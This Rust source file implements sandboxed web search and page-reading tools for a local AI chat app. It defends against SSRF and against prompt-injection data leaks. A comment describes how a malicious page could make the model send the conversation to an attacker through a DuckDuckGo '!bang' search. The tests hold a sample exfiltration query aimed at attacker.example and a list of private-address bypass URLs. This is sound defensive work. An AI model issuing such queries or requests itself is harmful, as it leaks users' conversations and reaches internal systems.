//! Web search and page reading, offered to the model as tools when the user turns web access on.
//!
//! Privacy: only the search query (to the chosen search provider) and the page requests leave the PC.
//! Chats, files and the rest of the conversation stay local.

use std::net::IpAddr;
use std::sync::LazyLock;
use std::time::Duration;

use anyhow::{anyhow, bail, Context, Result};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::settings::Settings;

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct SearchResult {
    pub title: String,
    pub url: String,
    pub snippet: String,
}

const MAX_RESULTS: usize = 8;
const MAX_PAGE_CHARS: usize = 8000;
/// Browsers are served normal pages; some sites block unknown clients.
const BROWSER_UA: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";

/// Tool definitions in the OpenAI format understood by llama-server.
pub fn tool_definitions() -> Value {
    json!([
        {
            "type": "function",
            "function": {
                "name": "web_search",
                "description": "Search the web. Use it for recent events, current facts, prices, versions, or anything you are not sure about. Returns titles, URLs and short snippets.",
                "parameters": {
                    "type": "object",
                    "properties": { "query": { "type": "string", "description": "The search query" } },
                    "required": ["query"]
                }
            }
        },
        {
            "type": "function",
            "function": {
                "name": "read_page",
                "description": "Read the text of a web page when a search snippet is not enough. Only URLs that appeared in your web_search results or that the user wrote can be opened; copy the URL exactly.",
                "parameters": {
                    "type": "object",
                    "properties": { "url": { "type": "string", "description": "Full http(s) URL" } },
                    "required": ["url"]
                }
            }
        }
    ])
}

/// Searches never follow redirects. Search engines redirect on shortcuts such as DuckDuckGo's
/// "!bang" commands, which forward the query to another website: a malicious page could make
/// the model search `!site https://attacker/?data=<the conversation>` and leak the chat.
fn search_client() -> &'static reqwest::Client {
    static CLIENT: LazyLock<reqwest::Client> = LazyLock::new(|| {
        reqwest::Client::builder()
            .user_agent(concat!("Locruss/", env!("CARGO_PKG_VERSION")))
            .redirect(reqwest::redirect::Policy::none())
            .connect_timeout(Duration::from_secs(15))
            .build()
            .expect("search client")
    });
    &CLIENT
}

/// Removes search-engine shortcuts that turn a search into a jump to another site:
/// "!bang" commands (DuckDuckGo, SearXNG) and DuckDuckGo's leading "\" ("I'm feeling lucky").
pub fn safe_query(query: &str) -> String {
    // What is sent is what the user is shown: nothing invisible rides along.
    crate::untrusted::strip_invisible(query)
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .replace('!', " ")
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .trim_start_matches(['\\', '/', ' '])
        .chars()
        .take(MAX_QUERY) // a search is a few words: never a way to send a whole text somewhere
        .collect()
}

/// The longest search Locruss sends to a search provider.
pub const MAX_QUERY: usize = 200;

fn no_redirect(resp: reqwest::Response, provider: &str) -> Result<reqwest::Response> {
    if resp.status().is_redirection() {
        bail!("{provider} tried to send the search to another website, which Locruss doesn't allow");
    }
    Ok(resp)
}

/// The provider the user chose. There is no automatic fallback: searches only ever go to that one,
/// so nothing is sent to a search engine (or with a key) the user didn't pick for it.
fn provider(s: &Settings) -> &'static str {
    match s.search_provider.as_str() {
        "brave" => "brave",
        "searxng" => "searxng",
        _ => "duckduckgo",
    }
}

pub fn provider_label(p: &str) -> &'static str {
    match p {
        "brave" => "Brave Search",
        "searxng" => "SearXNG",
        _ => "DuckDuckGo",
    }
}

/// Recent searches, so a repeated question doesn't search again (fewer requests, and less chance
/// of DuckDuckGo's temporary "human check").
const CACHE_TTL: Duration = Duration::from_secs(10 * 60);
const CACHE_MAX: usize = 64;
/// When it was searched, the provider that answered, and the results.
type Cached = (std::time::Instant, &'static str, Vec<SearchResult>);
static CACHE: LazyLock<std::sync::Mutex<std::collections::HashMap<String, Cached>>> = LazyLock::new(Default::default);

/// Forgets recent searches (used when the search settings change).
pub fn clear_cache() {
    CACHE.lock().unwrap().clear();
}

/// Searches the web with the chosen provider. Returns the results and the provider. If it fails
/// (blocked, quota used up, offline), the error says why; nothing is tried elsewhere.
pub async fn search(s: &Settings, query: &str) -> Result<(Vec<SearchResult>, &'static str)> {
    let query = safe_query(query);
    if query.is_empty() {
        bail!("empty search query");
    }
    let p = provider(s);
    let key = format!("{p}|{}|{}", s.searxng_url, query.to_lowercase());
    if let Some((at, p, r)) = CACHE.lock().unwrap().get(&key) {
        if at.elapsed() < CACHE_TTL {
            return Ok((r.clone(), *p));
        }
    }

    let http = search_client();
    let mut results = match p {
        "brave" => brave(http, &s.brave_api_key, &query).await,
        "searxng" => searxng(http, &s.searxng_url, &query).await,
        _ => duckduckgo(http, &query).await,
    }?;
    results.truncate(MAX_RESULTS);
    for r in &mut results {
        r.title = crate::untrusted::strip_invisible(&r.title);
        r.snippet = crate::untrusted::strip_invisible(&r.snippet);
    }
    let mut cache = CACHE.lock().unwrap();
    cache.retain(|_, (at, _, _)| at.elapsed() < CACHE_TTL);
    if cache.len() >= CACHE_MAX {
        if let Some(oldest) = cache.iter().min_by_key(|(_, (at, _, _))| *at).map(|(k, _)| k.clone()) {
            cache.remove(&oldest);
        }
    }
    cache.insert(key, (std::time::Instant::now(), p, results.clone()));
    Ok((results, p))
}

/// How long Locruss leaves DuckDuckGo alone after it blocked a search. Asking again during a block
/// keeps it going, so searches in that time are answered here, without a request.
const DDG_PAUSE: Duration = Duration::from_secs(5 * 60);
/// The least time between two searches sent to DuckDuckGo: a model that searches several times for
/// one answer otherwise sends them within a second, which is what triggers the block.
const DDG_SPACING: Duration = Duration::from_millis(2500);

/// DuckDuckGo's block and pacing: when searching may start again, and when the last search was sent.
#[derive(Default)]
struct Pacing {
    blocked_until: Option<std::time::Instant>,
    last_sent: Option<std::time::Instant>,
}
static DDG: LazyLock<std::sync::Mutex<Pacing>> = LazyLock::new(Default::default);

impl Pacing {
    /// A search wants to go out at `now`: refused while blocked; otherwise how long it must wait
    /// first (the slot is reserved, so searches started together go out one after another).
    fn next(&mut self, now: std::time::Instant) -> Result<Duration> {
        if let Some(until) = self.blocked_until.filter(|u| *u > now) {
            bail!(ddg_blocked(until - now));
        }
        self.blocked_until = None;
        let at = self.last_sent.map_or(now, |last| (last + DDG_SPACING).max(now));
        self.last_sent = Some(at);
        Ok(at - now)
    }

    fn blocked(&mut self, now: std::time::Instant) -> anyhow::Error {
        self.blocked_until = Some(now + DDG_PAUSE);
        anyhow::anyhow!(ddg_blocked(DDG_PAUSE))
    }
}

/// DuckDuckGo's temporary block, explained for the user (and the model, which passes it on).
fn ddg_blocked(left: Duration) -> String {
    let minutes = left.as_secs().div_ceil(60).max(1);
    format!(
        "DuckDuckGo temporarily blocked searches from this connection (this happens after many searches in a short \
         time). Locruss will not ask it again for about {minutes} minute{}, so the block can clear; nothing was sent to \
         any other search engine. To search right now, choose another search provider in Settings",
        if minutes == 1 { "" } else { "s" }
    )
}

async fn duckduckgo(http: &reqwest::Client, query: &str) -> Result<Vec<SearchResult>> {
    let wait = DDG.lock().unwrap().next(std::time::Instant::now())?;
    tokio::time::sleep(wait).await;
    let resp = http
        .post("https://html.duckduckgo.com/html/")
        .header("User-Agent", BROWSER_UA)
        .form(&[("q", query), ("kl", "wt-wt")])
        .timeout(Duration::from_secs(20))
        .send()
        .await
        .context("cannot reach DuckDuckGo")?;
    let resp = no_redirect(resp, "DuckDuckGo")?;
    if matches!(resp.status().as_u16(), 403 | 418 | 429) {
        return Err(DDG.lock().unwrap().blocked(std::time::Instant::now()));
    }
    let html = resp.error_for_status().context("DuckDuckGo refused the search")?.text().await?;

    static LINK: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#"(?s)class="result__a"[^>]*href="([^"]+)"[^>]*>(.*?)</a>"#).unwrap());
    static SNIPPET: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#"(?s)class="result__snippet"[^>]*>(.*?)</a>"#).unwrap());

    let results: Vec<SearchResult> = html
        .split("class=\"result results_links")
        .skip(1)
        .filter_map(|block| {
            let link = LINK.captures(block)?;
            let url = decode_ddg_url(&decode_entities(&link[1]));
            if !url.starts_with("http") || url.contains("duckduckgo.com/y.js") {
                return None; // ads
            }
            Some(SearchResult {
                title: clean_inline(&link[2]),
                url,
                snippet: SNIPPET.captures(block).map(|c| clean_inline(&c[1])).unwrap_or_default(),
            })
        })
        .collect();
    if results.is_empty() && html.contains("anomaly") {
        return Err(DDG.lock().unwrap().blocked(std::time::Instant::now()));
    }
    Ok(results)
}

/// DuckDuckGo sometimes wraps links as //duckduckgo.com/l/?uddg=<encoded url>.
fn decode_ddg_url(url: &str) -> String {
    if let Some(pos) = url.find("uddg=") {
        let enc = url[pos + 5..].split('&').next().unwrap_or("");
        return percent_decode(enc);
    }
    if let Some(rest) = url.strip_prefix("//") {
        return format!("https://{rest}");
    }
    url.to_string()
}

fn percent_decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        // Only a "%" followed by two hex digits is an escape (checked byte-wise first, so odd input
        // such as "%aé" can never split a multi-byte character and crash).
        if bytes[i] == b'%' && i + 2 < bytes.len() && bytes[i + 1].is_ascii_hexdigit() && bytes[i + 2].is_ascii_hexdigit() {
            if let Ok(b) = u8::from_str_radix(&s[i + 1..i + 3], 16) {
                out.push(b);
                i += 3;
                continue;
            }
        }
        out.push(if bytes[i] == b'+' { b' ' } else { bytes[i] });
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

async fn brave(http: &reqwest::Client, key: &str, query: &str) -> Result<Vec<SearchResult>> {
    if key.trim().is_empty() {
        bail!("Brave Search needs an API key (Settings → Web search)");
    }
    let resp = http
        .get("https://api.search.brave.com/res/v1/web/search")
        .query(&[("q", query), ("count", "8")])
        .header("X-Subscription-Token", key.trim())
        .header("Accept", "application/json")
        .timeout(Duration::from_secs(20))
        .send()
        .await
        .context("cannot reach Brave Search")?;
    let v: Value = no_redirect(resp, "Brave Search")?
        .error_for_status()
        .context("Brave Search refused the request (check the API key)")?
        .json()
        .await?;
    Ok(v["web"]["results"]
        .as_array()
        .map(|a| {
            a.iter()
                .map(|r| SearchResult {
                    title: clean_inline(r["title"].as_str().unwrap_or("")),
                    url: r["url"].as_str().unwrap_or("").into(),
                    snippet: clean_inline(r["description"].as_str().unwrap_or("")),
                })
                .collect()
        })
        .unwrap_or_default())
}

async fn searxng(http: &reqwest::Client, base: &str, query: &str) -> Result<Vec<SearchResult>> {
    let base = base.trim().trim_end_matches('/');
    if base.is_empty() {
        bail!("SearXNG needs the address of your server (Settings → Web search)");
    }
    let resp = http
        .get(format!("{base}/search"))
        .query(&[("q", query), ("format", "json")])
        .timeout(Duration::from_secs(20))
        .send()
        .await
        .context("cannot reach the SearXNG server")?;
    let v: Value = no_redirect(resp, "SearXNG")?
        .error_for_status()
        .context("SearXNG refused the request (is the JSON format enabled on the server?)")?
        .json()
        .await?;
    Ok(v["results"]
        .as_array()
        .map(|a| {
            a.iter()
                .map(|r| SearchResult {
                    title: clean_inline(r["title"].as_str().unwrap_or("")),
                    url: r["url"].as_str().unwrap_or("").into(),
                    snippet: clean_inline(r["content"].as_str().unwrap_or("")),
                })
                .collect()
        })
        .unwrap_or_default())
}

/// True only for addresses on the public internet (not this PC, the local/company network,
/// or special-purpose ranges). IPv4-mapped IPv6 addresses are checked as IPv4.
fn is_public_ip(ip: IpAddr) -> bool {
    match ip.to_canonical() {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            !(v4.is_private()
                || v4.is_loopback()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.is_broadcast()
                || v4.is_multicast()
                || v4.is_documentation()
                || o[0] == 0                                  // "this network"
                || (o[0] == 100 && (64..128).contains(&o[1]))  // carrier-grade NAT
                || (o[0] == 192 && o[1] == 0 && o[2] == 0)    // IETF protocol assignments
                || (o[0] == 198 && (o[1] == 18 || o[1] == 19)) // benchmarking
                || o[0] >= 240)                               // reserved
        }
        IpAddr::V6(v6) => {
            let s = v6.segments();
            !(v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || (s[0] & 0xfe00) == 0xfc00                  // unique local
                || (s[0] & 0xffc0) == 0xfe80                  // link local
                || (s[0] & 0xffc0) == 0xfec0                  // site local (old)
                || (s[0] == 0x2001 && s[1] == 0x0db8)         // documentation
                || (s[0] == 0x0064 && s[1] == 0xff9b)         // NAT64 (could map to private IPv4)
                // IPv4 carried inside IPv6 (could map to private IPv4): IPv4-compatible ::a.b.c.d,
                // SIIT ::ffff:0:a.b.c.d, 6to4 2002::/16, Teredo 2001::/32.
                || s[..6].iter().all(|x| *x == 0)
                || (s[..4].iter().all(|x| *x == 0) && s[4] == 0xffff && s[5] == 0)
                || s[0] == 0x2002
                || (s[0] == 0x2001 && s[1] == 0))
        }
    }
}

/// First check, on the address as written. Names are checked again when they are resolved
/// (see `PublicOnlyResolver`), because a public-looking name can point to a private address.
fn check_public_url(url: &reqwest::Url) -> Result<()> {
    if !matches!(url.scheme(), "http" | "https") {
        bail!("only http and https pages can be read");
    }
    let host = url.host_str().ok_or_else(|| anyhow!("the URL has no host"))?;
    let h = host.trim_matches(['[', ']']).trim_end_matches('.').to_lowercase();
    if let Ok(ip) = h.parse::<IpAddr>() {
        if !is_public_ip(ip) {
            bail!("local network addresses are not allowed");
        }
        return Ok(());
    }
    if h == "localhost" || h.ends_with(".localhost") || h.ends_with(".local") || h.ends_with(".internal")
        || h.ends_with(".lan") || h.ends_with(".home.arpa") || !h.contains('.')
    {
        bail!("local network addresses are not allowed");
    }
    Ok(())
}

/// Resolves names like the system does, then drops every non-public address. A name that only
/// points to private addresses (e.g. an intranet server, or a trick domain pointing to
/// 127.0.0.1) fails to connect.
struct PublicOnlyResolver;

impl reqwest::dns::Resolve for PublicOnlyResolver {
    fn resolve(&self, name: reqwest::dns::Name) -> reqwest::dns::Resolving {
        Box::pin(async move {
            let host = name.as_str().to_string();
            let addrs: Vec<std::net::SocketAddr> = tokio::net::lookup_host((host.as_str(), 0))
                .await?
                .filter(|a| is_public_ip(a.ip()))
                .collect();
            if addrs.is_empty() {
                return Err(format!("{host} is not a public internet address").into());
            }
            Ok(Box::new(addrs.into_iter()) as reqwest::dns::Addrs)
        })
    }
}

/// The connection used for pages the model asks to read: public addresses only (checked on
/// the final IP, on every redirect), no proxy (a proxy would resolve names itself), limited
/// redirects.
fn page_client() -> &'static reqwest::Client {
    static CLIENT: LazyLock<reqwest::Client> = LazyLock::new(|| {
        reqwest::Client::builder()
            .user_agent(BROWSER_UA)
            .dns_resolver(std::sync::Arc::new(PublicOnlyResolver))
            .no_proxy()
            .redirect(reqwest::redirect::Policy::custom(|attempt| {
                if attempt.previous().len() >= 5 {
                    attempt.error("too many redirects")
                } else if let Err(e) = check_public_url(attempt.url()) {
                    attempt.error(e.to_string())
                } else {
                    attempt.follow()
                }
            }))
            .connect_timeout(Duration::from_secs(10))
            .build()
            .expect("page client")
    });
    &CLIENT
}

/// Largest page body read (bytes); bigger pages are cut, so a huge page can't exhaust memory.
const MAX_PAGE_BYTES: usize = 3 * 1024 * 1024;

/// Returns the page title and readable text (trimmed to a size the model can handle).
pub async fn read_page(url: &str) -> Result<(String, String)> {
    let parsed = reqwest::Url::parse(url.trim()).context("not a valid URL")?;
    check_public_url(&parsed)?;
    let resp = page_client()
        .get(parsed)
        .timeout(Duration::from_secs(25))
        .send()
        .await
        .map_err(|e| anyhow::Error::new(e.without_url()))
        .context("cannot open the page")?;
    // (Without the address it ended at: after a redirect that is the site's own text.)
    let resp = resp.error_for_status().map_err(|e| anyhow::Error::new(e.without_url())).context("the site refused the request")?;
    let ctype = resp
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_lowercase();
    if !(ctype.is_empty() || ctype.contains("html") || ctype.contains("text") || ctype.contains("json") || ctype.contains("xml")) {
        // Only the kind's own characters: the rest of the line is the site's text.
        let kind: String = ctype.chars().take_while(|c| c.is_ascii_alphanumeric() || "/+.-".contains(*c)).take(40).collect();
        bail!("this page is not text ({kind}); it cannot be read");
    }
    let mut bytes = Vec::new();
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = futures_util::StreamExt::next(&mut stream).await {
        let chunk = chunk.context("connection lost while reading the page")?;
        let room = MAX_PAGE_BYTES - bytes.len();
        bytes.extend_from_slice(&chunk[..chunk.len().min(room)]);
        if bytes.len() >= MAX_PAGE_BYTES {
            break;
        }
    }
    let body = String::from_utf8_lossy(&bytes).into_owned();
    // Only what a person would see reaches the model (no hidden elements or invisible characters).
    // Parsing runs on a background thread, so a heavy page never stalls the app.
    let is_html = ctype.contains("html") || body.trim_start().starts_with('<');
    let scripted = is_html && body.to_ascii_lowercase().contains("<script");
    // A hard limit too: whatever a page contains, the chat never waits more than 10 seconds for it.
    let work = tokio::task::spawn_blocking(move || {
        if is_html {
            crate::untrusted::html_to_text(&body)
        } else {
            (String::new(), crate::untrusted::strip_invisible(&body))
        }
    });
    let (title, mut text) = tokio::time::timeout(Duration::from_secs(10), work)
        .await
        .map_err(|_| anyhow!("this page is too complex to read"))?
        .context("could not process the page")?;
    if needs_javascript(scripted, &text) {
        bail!("this page builds its content with JavaScript, which Locruss does not run, so almost none of its text could be read. Use another result");
    }
    if text.chars().count() > MAX_PAGE_CHARS {
        text = text.chars().take(MAX_PAGE_CHARS).collect::<String>() + "\n[… page truncated]";
    }
    Ok((title, text))
}

/// A page that came back nearly empty although it carries scripts: its content is built in the
/// browser. Locruss never runs a site's code, so this is said plainly and the search can move on.
fn needs_javascript(scripted: bool, text: &str) -> bool {
    scripted && text.split_whitespace().map(|w| w.chars().count()).sum::<usize>() < 200
}

fn clean_inline(s: &str) -> String {
    static TAG: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?s)<[^>]*>").unwrap());
    static WS: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\s+").unwrap());
    WS.replace_all(&decode_entities(&TAG.replace_all(s, "")), " ").trim().to_string()
}

fn decode_entities(s: &str) -> String {
    static ENT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"&(#x[0-9a-fA-F]+|#\d+|[a-zA-Z]+);").unwrap());
    ENT.replace_all(s, |c: &regex::Captures| {
        let e = &c[1];
        let ch = if let Some(hex) = e.strip_prefix("#x").or_else(|| e.strip_prefix("#X")) {
            u32::from_str_radix(hex, 16).ok().and_then(char::from_u32)
        } else if let Some(dec) = e.strip_prefix('#') {
            dec.parse().ok().and_then(char::from_u32)
        } else {
            match e {
                "amp" => Some('&'),
                "lt" => Some('<'),
                "gt" => Some('>'),
                "quot" => Some('"'),
                "apos" => Some('\''),
                "nbsp" => Some(' '),
                "mdash" => Some('—'),
                "ndash" => Some('–'),
                "hellip" => Some('…'),
                "rsquo" | "lsquo" => Some('\''),
                "rdquo" | "ldquo" => Some('"'),
                _ => None,
            }
        };
        ch.map(String::from).unwrap_or_else(|| c[0].to_string())
    })
    .into_owned()
}

/// Formats search results for the model.
pub fn results_for_model(results: &[SearchResult]) -> String {
    if results.is_empty() {
        return "No results found.".into();
    }
    results
        .iter()
        .enumerate()
        .map(|(i, r)| format!("[{}] {}\nURL: {}\n{}", i + 1, r.title, r.url, r.snippet))
        .collect::<Vec<_>>()
        .join("\n\n")
}

/// Search results as the model receives them: fenced and labelled as untrusted.
pub fn results_for_model_fenced(query: &str, results: &[SearchResult]) -> String {
    crate::untrusted::fence("search results", &format!("a web search for \"{query}\""), &results_for_model(results))
}

#[cfg(test)]
mod javascript_tests {
    #[test]
    fn nearly_empty_scripted_pages_are_named() {
        assert!(super::needs_javascript(true, "Loading…"));
        assert!(super::needs_javascript(true, "You need to enable JavaScript to run this app."));
        assert!(!super::needs_javascript(false, "Short page."));
        assert!(!super::needs_javascript(true, &"word ".repeat(100)));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_private_addresses() {
        for u in [
            "http://localhost:8080", "http://127.0.0.1", "http://192.168.1.1/admin", "http://10.0.0.5", "http://[::1]/",
            "http://intranet/", "file:///C:/x", "http://169.254.169.254/",
            // bypass attempts found in review
            "http://[::ffff:127.0.0.1]/", "http://[::ffff:192.168.1.1]/", "http://localhost./", "http://printer.local./",
            "http://0.0.0.0/", "http://2130706433/", "http://0x7f000001/", "http://[fc00::1]/", "http://[64:ff9b::a00:1]/",
            "http://nas.lan/", "http://router.home.arpa/",
            // IPv4 hidden inside IPv6 (second review)
            "http://[::7f00:1]/", "http://[::ffff:0:a00:1]/", "http://[2002:c0a8:101::1]/", "http://[2001:0:4136:e378::1]/",
        ] {
            assert!(check_public_url(&reqwest::Url::parse(u).unwrap()).is_err(), "{u}");
        }
        for u in ["https://example.com", "https://8.8.8.8/", "https://[2606:4700::1111]/"] {
            assert!(check_public_url(&reqwest::Url::parse(u).unwrap()).is_ok(), "{u}");
        }
    }

    #[test]
    fn search_shortcuts_that_redirect_are_removed() {
        // DuckDuckGo "!bang" commands forward the query to another site (a leak path).
        assert_eq!(safe_query("!securityheaders https://attacker.example/?d=secret"), "securityheaders https://attacker.example/?d=secret");
        assert_eq!(safe_query("weather lisbon !w"), "weather lisbon w");
        assert_eq!(safe_query(r"\ rust tauri"), "rust tauri"); // leading backslash = "I'm feeling lucky"
        assert_eq!(safe_query("  llama.cpp   release  "), "llama.cpp release");
        assert!(!safe_query("!!g test").contains('!'));
        assert_eq!(safe_query(&"word ".repeat(500)).chars().count(), MAX_QUERY);
        assert_eq!(safe_query("rust\u{200b}\u{202e} news\u{7}\ttoday"), "rust news today");
    }

    /// Names that look public but point to this PC must not be readable (checked at connect time).
    /// Uses the internet: `cargo test --lib -- --ignored live_dns_rebinding --nocapture`
    #[tokio::test]
    #[ignore]
    async fn live_dns_rebinding() {
        // localtest.me and *.nip.io are public DNS names that resolve to 127.0.0.1.
        for u in ["http://localtest.me/", "http://127.0.0.1.nip.io/", "http://192.168.1.1.nip.io/"] {
            let err = read_page(u).await.unwrap_err();
            println!("{u} -> {err:#}");
        }
    }

    /// Uses the internet: `cargo test --lib -- --ignored live`
    #[tokio::test]
    #[ignore]
    async fn live_search_and_read() {
        let (results, _) = search(&Settings::default(), "tauri 2 release notes").await.unwrap();
        assert!(!results.is_empty());
        for r in &results[..3.min(results.len())] {
            println!("{} | {} | {}", r.title, r.url, r.snippet.chars().take(80).collect::<String>());
        }
        let (title, text) = read_page(&results[0].url).await.unwrap();
        println!("PAGE: {title} ({} chars)\n{}", text.len(), text.chars().take(400).collect::<String>());
        assert!(text.len() > 200);
    }

    #[test]
    fn duckduckgo_is_paced_and_left_alone_while_it_blocks() {
        let t0 = std::time::Instant::now();
        let mut p = Pacing::default();
        // Searches started together go out one after another, 2.5 s apart; a later one goes at once.
        assert_eq!(p.next(t0).unwrap(), Duration::ZERO);
        assert_eq!(p.next(t0).unwrap(), DDG_SPACING);
        assert_eq!(p.next(t0 + Duration::from_secs(1)).unwrap(), DDG_SPACING * 2 - Duration::from_secs(1));
        assert_eq!(p.next(t0 + Duration::from_secs(60)).unwrap(), Duration::ZERO);
        // After a block nothing is sent for five minutes, and the message says how long is left.
        let t1 = t0 + Duration::from_secs(100);
        assert!(p.blocked(t1).to_string().contains("about 5 minutes"));
        let e = p.next(t1 + Duration::from_secs(4 * 60 + 10)).unwrap_err().to_string();
        assert!(e.contains("about 1 minute,") && e.contains("nothing was sent to any other search engine"), "{e}");
        assert!(p.next(t1 + DDG_PAUSE - Duration::from_secs(1)).is_err());
        assert_eq!(p.next(t1 + DDG_PAUSE + Duration::from_secs(1)).unwrap(), Duration::ZERO);
    }

    #[test]
    fn ddg_redirect() {
        assert_eq!(decode_ddg_url("//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fa%3Fb%3D1&rut=x"), "https://example.com/a?b=1");
        // Round-4 review: malformed escapes next to multi-byte characters used to crash the app.
        for odd in ["%aé", "%éa", "%", "%a", "100%", "%zz", "é%"] {
            let _ = percent_decode(odd); // must not panic
        }
        assert_eq!(percent_decode("caf%C3%A9 %aé"), "café %aé");
    }
}

#[cfg(test)]
mod provider_tests {
    use super::*;

    fn settings(provider_name: &str, brave_key: &str) -> Settings {
        Settings { search_provider: provider_name.into(), brave_api_key: brave_key.into(), ..Settings::default() }
    }

    #[test]
    fn only_the_chosen_provider_is_used() {
        // A saved Brave key is never used unless Brave is the chosen provider.
        assert_eq!(provider(&settings("duckduckgo", "key")), "duckduckgo");
        assert_eq!(provider(&settings("brave", "key")), "brave");
        assert_eq!(provider(&settings("searxng", "key")), "searxng");
        assert_eq!(provider(&settings("something-else", "")), "duckduckgo");
    }
}
